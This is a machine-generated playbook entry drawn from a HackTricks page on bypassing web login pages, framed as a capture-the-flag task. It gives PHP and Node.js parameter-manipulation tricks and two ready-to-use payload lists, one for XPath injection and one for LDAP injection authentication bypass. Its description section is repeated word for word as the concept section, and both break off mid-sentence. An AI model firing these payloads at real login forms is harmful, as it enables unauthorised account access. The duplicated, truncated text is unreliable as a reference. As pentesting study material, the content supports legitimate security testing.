# Login Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A16B30DDD11ABBEB`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/login-bypass/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/login-bypass/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

If you find a login page, here you can find some techniques to try to bypass it: Check for comments inside the page (scroll down and to the right?) Check if you can directly access the restricted pages Check to not send the parameters (do not send any or only 1) Check the PHP comparisons error: user[]=a&pwd=b , user=a&pwd[]=b , user[]=a&pwd[]=b Change content type to json and send json values (bool true included) If you get a response saying that POST is not supported you can try to send the JSON in the body but with a GET request with Content-Type: application/json Check nodejs potential parsing error (read this): password[password]=1 Nodejs will transform that payload to a query similar to

## Concept

If you find a login page, here you can find some techniques to try to bypass it: Check for comments inside the page (scroll down and to the right?) Check if you can directly access the restricted pages Check to not send the parameters (do not send any or only 1) Check the PHP comparisons error: user[]=a&pwd=b , user=a&pwd[]=b , user[]=a&pwd[]=b Change content type to json and send json values (bool true included) If you get a response saying that POST is not supported you can try to send the JSON in the body but with a GET request with Content-Type: application/json Check nodejs potential parsing error (read this): password[password]=1 Nodejs will transform that payload to a query similar to

## Objective

Reproduce the documented solution for Login Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- XPath Injection authentication bypass
- LDAP Injection authentication bypass

## Phases

### exploitation: XPath Injection authentication bypass

Here you can find several tricks to bypass the login via XPath Injection.

Documented artifact:
' or '1'='1
' or ''='
' or 1]%00
' or /* or '
' or "a" or '
' or 1 or '
' or true() or '
'or string-length(name(.))<10 or'
'or contains(name,'adm') or'
'or contains(.,'adm') or'
'or position()=2 or'
admin' or '
admin' or '1'='2

### exploitation: LDAP Injection authentication bypass

Here you can find several tricks to bypass the login via LDAP Injection.

Documented artifact:
*
*)(&
*)(|(&
pwd)
*)(|(*
*))%00
admin)(&)
pwd
admin)(!(&(|
pwd))
admin))(|(|

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/login-bypass/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/login-bypass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
